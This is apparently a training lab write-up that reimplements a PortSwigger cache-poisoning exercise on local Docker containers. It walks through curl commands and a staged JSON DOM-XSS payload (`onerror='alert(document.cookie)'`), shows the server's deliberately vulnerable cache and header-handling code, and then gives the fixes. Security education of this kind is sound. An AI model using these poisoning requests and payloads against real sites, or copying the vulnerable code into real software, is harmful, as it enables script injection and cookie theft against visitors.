# Lab: Combining web cache poisoning vulnerabilities

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Original lab URL pattern:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** poison the cache with a response that executes `alert(document.cookie)` in the visitor's browser. A user visits the home page roughly once a minute and their language is set to English.
>
> **Source:** [PortSwigger Web Security Academy — Combining web cache poisoning vulnerabilities](https://portswigger.net/web-security/web-cache-poisoning/exploiting/combining-web-cache-poisoning-vulnerabilities)

A white-box (white-box) reimplementation: instead of blind black-box probing, you read the exact source that lets the cache both store and serve attacker-controlled responses, trace the request flow through the in-process cache, and reproduce the official solution verbatim on your own containers.

---

## 1. TL;DR — run the lab

```bash
docker compose up --build
```

The lab uses the public wildcard DNS **`lvh.me`** (→ `127.0.0.1`), so no `hosts` file editing is needed:

| Service | URL | Runs |
|---|---|---|
| `lab` | http://academy.lvh.me:6800 | **Vulnerable** server (`server.py`) — attack this one |
| `lab-secure` | http://academy.lvh.me:6801 | **Fixed** server (`secure_server.py`) — for comparison |
| `exploit-server` | http://localhost:6802/resources/json/translations.json | Attacker infrastructure — serves the malicious translations JSON |

No Docker? `pip install -r requirements.txt`, then run `py server.py` (Python ≥ 3.11).

```bash
# Flush the app's cache (re-do the lab cleanly)
curl -s 'http://127.0.0.1:6800/reset' -H 'Host: academy.lvh.me:6800' >/dev/null

# Run the automated verify (no browser needed — asserts the exact bytes the
# victim's browser would receive and execute):
py tests/verify_combining_poisoning.py
# -> 17 passed, 0 failed / RESULT: SOLVED
```

---

## 2. The challenge

The blog home page loads a translations JSON and renders UI text from it:

```html
<script src="/resources/json/translations.json"></script>
<script>initTranslations(translations);</script>
```

The app sits behind a **cache** that stores GET responses keyed **only on the request URL** (path + query). Headers are not part of the key. Behind the cache, the app honours two attacker-controlled headers:

```
X-Forwarded-Host: <attacker host>   → the server fetches translations JSON from THAT host
X-Original-URL:   /setlang\es       → overrides the request path; a backslash path is
                                       normalised into a *cacheable* 302 → /setlang/es
```

`initTranslations()` renders translation values with `innerHTML` for every language **except English** — so a translation value like `</a><img src=1 onerror='alert(document.cookie)' />` is a DOM-XSS payload.

The victim's language is English, so you cannot exploit them directly. You must **combine two poisoned responses**: force them to the Spanish page (via the cacheable backslash-302) *and* make that Spanish page load your malicious JSON (via X-Forwarded-Host).

Start here:

```
http://academy.lvh.me:6800/
```

---

## 3. Solution step-by-step (mirrors the official solution, on local hosts)

### Step 1 — identify the supported headers

With Burp (or `curl`), probe the home page. Both `X-Forwarded-Host` and `X-Original-URL` change the response, so they are supported (Param Miner in the real lab finds them).

### Step 2 — X-Forwarded-Host imports arbitrary JSON

The app builds the translations URL as `http://<X-Forwarded-Host>/resources/json/translations.json`:

```bash
curl -s 'http://127.0.0.1:6800/?localized=1' \
  -H 'Host: academy.lvh.me:6800' \
  -H 'X-Forwarded-Host: localhost:6802' | grep -o "onerror='alert(document.cookie)'"
# -> onerror='alert(document.cookie)'   (payload reflected from exploit server)
```

### Step 3 — stage the malicious JSON on the exploit server

On the exploit server, serve `/resources/json/translations.json` with `Access-Control-Allow-Origin: *` and a malicious `es` translation:

```json
{
    "en": { "name": "English" },
    "es": {
        "name": "español",
        "translations": {
            "Return to list": "Volver a la lista",
            "View details": "</a><img src=1 onerror='alert(document.cookie)' />",
            "Description:": "Descripción"
        }
    }
}
```

(In this white-box lab `exploit_server.py` already serves exactly this at `http://localhost:6802/resources/json/translations.json`.)

### Step 4 — poison the Spanish page (GET /?localized=1)

```bash
# cache-buster first so we don't seed the real key, then poison it:
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:6800/?localized=1&cb=1' -H 'Host: academy.lvh.me:6800'
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:6800/?localized=1' \
  -H 'Host: academy.lvh.me:6800' -H 'X-Forwarded-Host: localhost:6802'
# now a CLEAN request (no headers) is served the poisoned body:
curl -s -D- 'http://127.0.0.1:6800/?localized=1' -H 'Host: academy.lvh.me:6800' | grep -E 'X-Cache|onerror'
# -> X-Cache: hit  +  onerror='alert(document.cookie)'
```

### Step 5 — find the cacheable language-forcing redirect

Changing language normally hits `/setlang/es`, which sets a `lang=es` cookie → that response carries `Set-Cookie` → **not cacheable**. But the home page sometimes uses backslashes as a separator, and the server normalises them with a redirect:

```bash
curl -s -D- -o /dev/null 'http://127.0.0.1:6800/' \
  -H 'Host: academy.lvh.me:6800' -H 'X-Original-URL: /setlang\es' | grep -E 'HTTP/|Location:|Set-Cookie:|Cache-Control:'
# -> HTTP/1.1 302  Location: /setlang/es     (NO Set-Cookie → cacheable!)
```

### Step 6 — poison the home page (GET /)

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:6800/' \
  -H 'Host: academy.lvh.me:6800' -H 'X-Original-URL: /setlang\es'
# clean victim (lang=en) now gets forced to Spanish:
curl -s -D- -o /dev/null 'http://127.0.0.1:6800/' -H 'Host: academy.lvh.me:6800' -H 'Cookie: lang=en' \
  | grep -E 'X-Cache|Location:'
# -> X-Cache: hit   Location: /setlang/es
```

### Step 7 — simulate the victim

1. Victim (lang=en) visits `/` → cache serves the poisoned **302 → /setlang/es**.
2. Browser follows it → `/setlang/es` sets `lang=es` cookie, redirects to `/?localized=1`.
3. `/?localized=1` is served from cache with the **poisoned malicious JSON**.
4. `initTranslations()` (lang=es ≠ en) writes the translation value via `innerHTML` → `alert(document.cookie)` fires.

Replay both poison requests in sequence to keep both cache entries poisoned until the victim visits (the verify script does this and prints `RESULT: SOLVED`).

---

## 4. White-box: the vulnerable code

All in [`lab_common.py`](lab_common.py):

- **Cache keyed only on URL** — `cache_key()` returns `request.path + "?" + query`; header variants are never part of the key:
  ```python
  def cache_key(request):
      qs = request.query_string
      return request.path + (("?" + qs) if qs else "")
  ```
- **X-Forwarded-Host sink** — `home()` fetches the translations JSON from the attacker host when the header is present (vulnerable build only):
  ```python
  xfh = request.headers.get("X-Forwarded-Host")
  if xfh and not app_secure():
      ok, translations_text = fetch_remote_json(xfh, "/resources/json/translations.json")
  ```
- **X-Original-URL + backslash normalisation** — the backslash path yields a 302 with **no Set-Cookie**, so `cache_store()` stores it:
  ```python
  if "\\" in path:
      norm = path.replace("\\", "/")
      resp = web.HTTPFound(norm)          # cacheable 302
  ```
- **DOM-XSS sink** — `initTranslations()` in `HOME_HTML` uses `innerHTML` for non-English languages.

---

## 5. How to fix

The fixed build (`secure_server.py` → `build_app(secure=True)`):

1. **Never trust `X-Forwarded-Host` / `X-Original-URL` from untrusted peers** — only honour them from configured reverse proxies (none in this lab, so they are ignored; translations always come from the real file and the path is never overridden).
2. **Vary the cache on the headers that change the response** — `Vary: X-Forwarded-Host, X-Original-URL, Cookie` so a poisoned variant is never served to a clean request.
3. **Make the normalisation redirect uncacheable** — the backslash 302 is emitted with `Cache-Control: no-store`.
4. In production: also key CDN caches on the full set of request headers that influence the response, and add `Cache-Control: private` to any response that varies on cookies.

---

## 6. Learning checklist

- [ ] A cache that keys only on the URL can be poisoned via *any* header the backend honours.
- [ ] `X-Forwarded-Host` / `X-Original-URL` are classic unkeyed-input headers (find them with Param Miner).
- [ ] A redirect that carries no `Set-Cookie` is cacheable — the backslash-normalisation 302 is the covert channel here.
- [ ] DOM-XSS via `innerHTML` on JSON data is exploitable when the JSON source can be swapped (here: via X-Forwarded-Host).
- [ ] Chain two poisoned cache entries (force language + inject payload) to hit a victim whose own settings you cannot control.
- [ ] Fix = trust-proxy allowlist for forwarded headers + `Vary` on the cache + `no-store` on normalisation redirects.

---

*White-box reimplementation for the [PortSwigger Labs write-ups](../../../README.md). Source: PortSwigger Web Security Academy — [Combining web cache poisoning vulnerabilities](https://portswigger.net/web-security/web-cache-poisoning/exploiting/combining-web-cache-poisoning-vulnerabilities).*
